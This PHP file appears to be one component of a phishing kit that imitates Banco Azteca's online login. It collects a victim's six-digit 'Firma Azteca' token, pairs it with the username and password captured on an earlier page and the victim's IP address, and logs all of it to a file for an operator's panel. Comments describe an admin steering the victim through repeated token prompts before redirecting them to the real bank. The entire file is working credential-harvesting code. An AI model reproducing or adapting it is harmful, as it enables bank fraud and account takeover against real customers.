<?php
session_start();

// En producción, ocultar errores
// ini_set('display_errors', 1);
// error_reporting(E_ALL);

// --- 1. CAPTURA DE IP REAL (Esencial en Render por el proxy) ---
$ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'IP Desconocida';
if (strpos($ip_cliente, ',') !== false) {
    $ip_parts = explode(',', $ip_cliente);
    $ip_cliente = trim($ip_parts[0]);
}
$ip_cliente = trim($ip_cliente);

// --- 2. DEFINICIÓN DE RUTAS ---
$ruta_datos = "/tmp/datos.txt";

// Aseguramos que el archivo principal exista
if (!file_exists($ruta_datos)) {
    @file_put_contents($ruta_datos, "");
}

// --- 3. PROCESAMIENTO POR POST (Formulario de Firma Azteca desde acces.php) ---
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // Recibimos el token de 6 dígitos
    if (isset($_POST['token_completo'])) {
        
        // Sanitizamos: solo números
        $token = preg_replace('/[^0-9]/', '', trim($_POST['token_completo']));
        
        // VALIDACIÓN ESTRICTA: debe tener exactamente 6 dígitos
        if (strlen($token) !== 6) {
            // Token inválido, devolvemos al usuario a la pantalla del token
            header("Location: acces.php?error=vencido");
            exit();
        }
        
        // Recuperamos usuario y clave desde la SESIÓN (los puso guardar_login.php)
        $usuario = $_SESSION['usuario'] ?? null;
        $clave   = $_SESSION['clave']   ?? null;
        
        // Si no hay sesión de usuario, significa que alguien llegó aquí sin hacer login
        if ($usuario === null || $clave === null) {
            header("Location: index.php");
            exit();
        }

        // Construimos el registro final con el formato que espera el panel
        $registro = "Fecha: " . date("Y-m-d H:i:s") 
                  . " | IP: " . $ip_cliente 
                  . " | Usuario/Cuenta: " . $usuario 
                  . " | Clave: " . $clave 
                  . " | Firma Azteca / Token: " . $token 
                  . " | Estado: Token Recibido\n";

        // Escribimos de forma segura (LOCK_EX evita corrupción por concurrencia)
        @file_put_contents($ruta_datos, $registro, FILE_APPEND | LOCK_EX);

        // 🔵 NO se resetea intentos_token aquí.
        // El contador solo lo incrementa el admin desde el panel (panel.php).
        // Al 3er clic en "Solicitar Token", el usuario es redirigido al banco.

        // Redirigimos a la pantalla de espera final
        header("Location: espera.php");
        exit();
    }
    
    // Si llega un POST sin token_completo, lo ignoramos y devolvemos al index
    header("Location: index.php");
    exit();
}

// --- 4. ACCESO DIRECTO POR GET (sin POST) ---
// Si alguien visita este archivo directamente, se le redirige al index
header("Location: index.php");
exit();
?>
